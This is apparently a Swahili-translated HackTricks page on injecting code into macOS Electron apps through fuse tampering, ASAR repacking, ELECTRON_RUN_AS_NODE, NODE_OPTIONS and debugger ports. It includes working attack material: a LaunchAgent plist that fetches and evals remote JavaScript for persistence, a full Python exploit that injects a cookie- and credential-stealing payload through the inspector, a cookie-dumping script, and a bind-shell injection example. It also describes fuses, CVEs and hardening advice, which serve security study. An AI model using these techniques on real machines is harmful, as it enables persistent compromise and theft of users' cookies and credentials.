# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Uingizaji wa msimbo kwenye programu za Electron za macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Taarifa za Msingi

Ikiwa hujui Electron ni nini, unaweza kupata [**taarifa nyingi hapa**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Lakini kwa sasa fahamu tu kwamba Electron huendesha **node**.\
Na node ina **vigezo** na **vigezo vya mazingira** vinavyoweza kutumiwa **kuifanya itekeleze msimbo mwingine** badala ya faili iliyobainishwa.

Kwa maelezo kuhusu sharti la uandishi wa ndani kwenye mifumo mbalimbali na njia za ASAR/V8 snapshot, tazama [Uingizaji wa msimbo wa ndani wa Electron na uharibifu wa snapshot](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Vifuse vya Electron

[**Electron Fuses**](https://www.electronjs.org/docs/latest/tutorial/fuses) ni mipangilio ya wakati wa ujenzi iliyo katika programu ya Electron. Hudhibiti vipengele vya hiari vya wakati wa utekelezaji na upakiaji wa msimbo wa programu. Ulinzi wake hutegemea usanidi wa programu iliyofungashwa.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: Ikiwa imezimwa, huzuia matumizi ya kigezo cha mazingira **`ELECTRON_RUN_AS_NODE`** kuingiza msimbo.
- **`EnableNodeCliInspectArguments`**: Ikiwa imezimwa, vigezo kama `--inspect`, `--inspect-brk` havitazingatiwa. Huzuia njia hii ya kuingiza msimbo.
- **`EnableEmbeddedAsarIntegrityValidation`**: Huwasha **uthibitishaji wa wakati wa utekelezaji wa Electron** wa `app.asar`, si ukaguzi wa sahihi ya macOS wa kumbukumbu hiyo. Electron huthibitisha kichwa chake dhidi ya heshi iliyotolewa wakati wa ufungashaji na husitisha ikiwa heshi inayotarajiwa haipo au hailingani.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: Huzuia utatuzi wa sehemu ya kuanzia ya programu kwenye **`app.asar`** pekee, na kuondoa njia mbadala za **`app`** na **`default_app.asar`** . Ikiunganishwa na uadilifu wa ASAR, hili hulinda njia ya utafutaji wa msimbo wa programu. Si hakikisho linalojumuisha kila utaratibu wa upakiaji wa msimbo wakati wa utekelezaji.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: Ikiwa imewezeshwa, mchakato wa kivinjari hutumia faili inayoitwa `browser_v8_context_snapshot.bin` kwa snapshot yake ya V8.

Fuse nyingine ya kuvutia ambayo haitazuia uingizaji wa msimbo ni:

- **EnableCookieEncryption**: Ikiwa imewezeshwa, hifadhi ya vidakuzi kwenye diski husimbwa kwa njia fiche kwa kutumia funguo za kriptografia za mfumo wa uendeshaji.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Kukagua Electron Fuses

Unaweza **kukagua alama hizi** kutoka kwenye programu kwa kutumia:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Kurekebisha Electron Fuses

Kama [**nyaraka zinavyotaja**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), usanidi wa **Electron Fuses** hufanywa ndani ya **programu-tumizi ya Electron** , ambayo mahali fulani ina mfuatano wa herufi **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`**.<sup>[[1]](#references)</sup>

Katika programu za macOS, kwa kawaida hii huwa kwenye `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Unaweza kupakia faili hii katika [https://hexed.it/](https://hexed.it/) na kutafuta mfuatano uliotangulia. Baada ya mfuatano huu unaweza kuona katika ASCII nambari "0" au "1" inayoonyesha kama kila fuse imezimwa au imewashwa. Badilisha tu msimbo wa heksadesimali (`0x30` ni `0` na `0x31` ni `1`) ili **kubadilisha thamani za fuse**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Kumbuka kwamba ukijaribu **kubatilisha** **jozi ya mfumo wa Electron `Electron Framework`** ndani ya programu kwa kutumia baiti hizi zilizobadilishwa, programu haitafanya kazi.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>RCE kwa kuongeza msimbo kwenye Programu za Electron

Huenda kukawa na **faili za nje za JS/HTML** zinazotumiwa na Programu ya Electron, kwa hiyo mshambulizi anaweza kuingiza msimbo katika faili hizi, ambazo saini zake hazitakaguliwa, na kutekeleza msimbo wowote katika muktadha wa programu.

> [!CAUTION]
> Hata hivyo, kwa sasa kuna vikwazo 2:
>
> - Ruhusa ya **`kTCCServiceSystemPolicyAppBundles`** **inahitajika** ili kurekebisha Programu, kwa hiyo kwa chaguo-msingi hili haliwezekani tena.
> - **`EnableEmbeddedAsarIntegrityValidation`** na **`OnlyLoadAppFromAsar`** ni mipangilio katika **programu ya Electron**, si sifa za kumbukumbu ya ASAR. Zote mbili **zimezimwa kwa chaguomsingi** katika Electron. Mchapishaji wa programu lazima aziwashe wakati wa kufungasha; kagua toleo halisi lililoundwa badala ya kudhani kuwa zimewashwa.<sup>[[1]](#references)</sup>
>
> Hivyo kufanya njia hii ya shambulio kuwa ngumu zaidi (au isiwezekane).

Kumbuka kwamba inawezekana kukwepa sharti la **`kTCCServiceSystemPolicyAppBundles`** kwa kunakili programu hadi saraka nyingine (kama vile **`/tmp`**), kubadilisha jina la folda ya **`app.app/Contents`** kuwa **`app.app/NotCon`**, **kurekebisha** faili ya **asar** kwa kutumia msimbo wako **hasidi** , kuipa tena jina **`app.app/Contents`** na kuiendesha.<sup>[[5]](#references)</sup>

Unaweza kufungua msimbo kutoka kwenye faili ya asar kwa kutumia:

```bash
npx asar extract app.asar app-decomp
```

Na kuifunga tena baada ya kuirekebisha kwa kutumia:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>RCE kwa kutumia ELECTRON_RUN_AS_NODE

Kulingana na [**hati**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), ikiwa kigezo hiki cha mazingira kimewekwa, kitaanzisha mchakato kama mchakato wa kawaida wa Node.js.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Ikiwa fuse ya **`RunAsNode`** imezimwa, kigezo cha mazingira **`ELECTRON_RUN_AS_NODE`** kitapuuzwa, na hili halitafanya kazi.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Uingizaji kupitia Plist ya Programu

Kama [**ilivyopendekezwa hapa**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), unaweza kutumia vibaya kigezo hiki cha mazingira katika plist ili kudumisha uwepo:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>RCE kwa kutumia `NODE_OPTIONS`

Unaweza kuhifadhi payload katika faili tofauti na kuitekeleza:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Ikiwa fuse ya **`EnableNodeOptionsEnvironmentVariable`** **imezimwa**, programu **itapuuza** kigezo cha mazingira **NODE_OPTIONS** inapoanzishwa, isipokuwa kigezo cha mazingira **`ELECTRON_RUN_AS_NODE`** kiwe kimewekwa, ambacho pia **kitapuuzwa** ikiwa fuse ya **`RunAsNode`** imezimwa.
>
> Usipoweka **`ELECTRON_RUN_AS_NODE`** , utaona **hitilafu**: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Uingizaji kupitia Plist ya Programu

Unaweza kutumia vibaya kigezo hiki cha mazingira katika plist ili kudumisha uendelevu kwa kuongeza funguo hizi:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>Utekelezaji wa msimbo wa mbali kwa kutumia ukaguzi

Kulingana na [**hili**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), ukitekeleza programu ya Electron kwa kutumia alama kama vile **`--inspect`**, **`--inspect-brk`** na **`--remote-debugging-port`**, **mlango wa utatuzi utafunguliwa** ili uweze kuunganisha humo (kwa mfano kupitia Chrome kwenye `chrome://inspect`) na utaweza **kuingiza msimbo humo** au hata kuzindua michakato mipya.<sup>[[7]](#references)</sup>\
Kwa mfano:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

Katika [**makala haya ya blogu**](https://hackerone.com/reports/1274695), utatuzi huu unatumiwa vibaya kuifanya Chrome isiyo na kiolesura **ipakue faili zozote katika maeneo yoyote**.<sup>[[8]](#references)</sup>

> [!TIP]
> Ikiwa programu ina njia yake maalum ya kuangalia kama vigezo vya mazingira au vigezo kama vile `--inspect` vimewekwa, unaweza kujaribu **kuikwepa** wakati wa utekelezaji kwa kutumia hoja `--inspect-brk`, ambayo **itasimamisha utekelezaji** mwanzoni mwa programu na kukuwezesha kufanya ukwepaji (kwa mfano, kwa kubadilisha hoja au vigezo vya mazingira vya mchakato wa sasa).

Ufuatao ni unyonyaji ambapo, kwa kufuatilia na kutekeleza programu kwa hoja `--inspect-brk`, iliwezekana kukwepa ulinzi wake maalum (kwa kubadilisha hoja za mchakato ili kuondoa `--inspect-brk`) na kisha kuingiza mzigo wa JS ili kutoa vidakuzi na vitambulisho vya kuingia kutoka kwenye programu:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Ikiwa fuse ya **`EnableNodeCliInspectArguments`** imezimwa, programu **itapuuza vigezo vya Node** (kama vile `--inspect`) inapozinduliwa, isipokuwa kigezo cha mazingira **`ELECTRON_RUN_AS_NODE`** kiwe kimewekwa, ambacho pia **kitapuuzwa** ikiwa fuse ya **`RunAsNode`** imezimwa.
>
> Hata hivyo, bado unaweza kutumia **kigezo cha Electron `--remote-debugging-port=9229`** , lakini mzigo wa awali hautafanya kazi kutekeleza michakato mingine.

Kwa kutumia kigezo **`--remote-debugging-port=9222`** , inawezekana kuiba baadhi ya taarifa kutoka kwenye Programu ya Electron, kama vile **historia** (kwa amri za GET) au **vidakuzi** vya kivinjari (kwa kuwa **husimbuliwa** ndani ya kivinjari na kuna **mwisho wa JSON** unaoweza kuvipatia).

Unaweza kujifunza jinsi ya kufanya hivyo [**hapa**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) na [**hapa**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f), na kutumia zana ya kiotomatiki [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) au hati rahisi kama hii:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Uingizaji kupitia Plist ya Programu

Unaweza kutumia vibaya kigezo hiki cha mazingira katika plist ili kudumisha uendelevu kwa kuongeza funguo hizi:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Kukwepa TCC kwa Kutumia Vibaya Matoleo ya Zamani

> [!TIP]
> Daemoni ya TCC ya macOS haihakiki toleo la programu lililotekelezwa. Kwa hivyo, ikiwa **huwezi kuingiza msimbo katika programu ya Electron** kwa kutumia mojawapo ya mbinu zilizotangulia, unaweza kupakua toleo la awali la programu na kuingiza msimbo humo, kwa kuwa bado itapewa ruhusa za TCC (isipokuwa Trust Cache izuie).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Tekeleza Msimbo Usio wa JS

Mbinu zilizotangulia zitakuwezesha kuendesha **msimbo wa JS ndani ya mchakato wa programu ya Electron**. Hata hivyo, kumbuka kwamba **michakato ya watoto huendeshwa chini ya wasifu uleule wa sandbox** kama programu kuu na **hurithi ruhusa zake za TCC**.\
Kwa hiyo, ikiwa unataka kutumia vibaya entitlements ili kufikia kamera au maikrofoni, kwa mfano, unaweza tu **kuendesha programu nyingine ya jozi kutoka kwenye mchakato huo**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Athari Maarufu za Usalama za Electron kwenye macOS (2023–2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – Kupita ukaguzi wa uadilifu wa ASAR

Electron ≤22.3.23 na matoleo kadhaa ya awali ya 23–27 yaliruhusu mshambulizi mwenye ruhusa ya kuandika kwenye folda ya `.app/Contents/Resources` kupita fuse za `embeddedAsarIntegrityValidation` **na** `onlyLoadAppFromAsar`. Hitilafu ilikuwa *mkanganyiko wa aina ya faili* katika kikagua uadilifu, ulioruhusu **folda iliyoundwa kwa makusudi iitwayo `app.asar`** kupakiwa badala ya hifadhi iliyothibitishwa, kwa hiyo JavaScript yoyote iliyowekwa ndani ya folda hiyo iliendeshwa programu ilipoanzishwa. Kwa hiyo, hata wauzaji waliofuata mwongozo wa kuimarisha usalama na kuwezesha fuse zote mbili bado walikuwa hatarini kwenye macOS.<sup>[[3]](#references)</sup>

Matoleo ya Electron yaliyorekebishwa: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** na **27.0.0-alpha.7**. Washambuliaji wanaopata programu inayotumia toleo la zamani wanaweza kubadilisha `Contents/Resources/app.asar` na folda yao wenyewe ili kutekeleza msimbo kwa kutumia entitlements za TCC za programu hiyo.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>Msururu wa CVE wa 2024 wa “RunAsNode” / “enableNodeCliInspectArguments”

Mnamo Januari 2024, mfululizo wa CVE (CVE-2024-23738 hadi CVE-2024-23743) ulionyesha kwamba programu nyingi za Electron husambazwa huku fuse za **RunAsNode** na **EnableNodeCliInspectArguments** zikiwa bado zimewashwa. Kwa hiyo, mshambulizi wa ndani anaweza kuanzisha tena programu kwa kutumia kigezo cha mazingira `ELECTRON_RUN_AS_NODE=1` au bendera kama vile `--inspect-brk` ili kuibadilisha kuwa mchakato wa Node.js *wa jumla* na kurithi ruhusa zote za sandbox na TCC za programu hiyo.<sup>[[4]](#references)</sup>

Ingawa timu ya Electron ilipinga ukadiriaji wa “muhimu” na kubainisha kwamba mshambulizi tayari anahitaji uwezo wa kutekeleza msimbo ndani ya mashine, suala hili bado lina manufaa baada ya uvamizi kwa sababu hubadilisha kifurushi chochote cha Electron kilicho hatarini kuwa programu ya *kutumia kilichopo kwenye mfumo* inayoweza, kwa mfano, kusoma Anwani, Picha au rasilimali nyingine nyeti ambazo hapo awali zilipewa programu ya kompyuta ya mezani.<sup>[[4]](#references)</sup>

Mwongozo wa kujilinda kutoka kwa watunzaji wa Electron:<sup>[[4]](#references)</sup>

* Zima fuse za `RunAsNode` na `EnableNodeCliInspectArguments` katika matoleo ya uzalishaji.
* Tumia API mpya zaidi ya **UtilityProcess** ikiwa programu yako inahitaji kihalali mchakato saidizi wa Node.js badala ya kuwezesha fuse hizo tena. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Uingizaji wa Kiotomatiki

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

Zana ya [**electroniz3r**](https://github.com/r3ggi/electroniz3r) inaweza kutumiwa kwa urahisi **kutafuta programu za Electron zilizo hatarini** ambazo zimesakinishwa na kuingiza msimbo ndani yake. Zana hii itajaribu kutumia mbinu ya **`--inspect`** :<sup>[[5]](#references)</sup>

Unahitaji kuikusanya wewe mwenyewe, kisha unaweza kuitumia hivi:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki iliundwa kuweka mlango wa nyuma kwenye programu za Electron kwa kubadilisha faili za JavaScript za programu hizo na faili za JavaScript za Loki Command & Control.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Fuse za Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Kuingiza msimbo kwenye macOS kupitia mifumo ya wahusika wengine - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Kukwepa uadilifu wa ASAR kupitia mkanganyiko wa aina ya faili (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Taarifa kuhusu CVE za 'runAsNode' - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - Kugeuza macOS kuwa Electron: faragha kama silaha mpya katika ghala lako la timu nyekundu - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Vigezo vya mazingira | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Kwa nini programu za Electron haziwezi kuhifadhi siri zako kwa usiri: chaguo la --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [Ripoti ya HackerOne #1274695 - Utatuzi wa hitilafu wa Electron umetumiwa vibaya kupakua faili zozote](https://hackerone.com/reports/1274695)
- [9] [Mikono kwenye mtungi wa vidakuzi: Kuchota vidakuzi kwa kutumia mlango wa utatuzi wa mbali wa Chromium - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Utatuzi wa hitilafu za uchotaji wa vidakuzi kwa kutumia kitatuzi cha mbali cha Chromium - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [Uadilifu wa ASAR - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
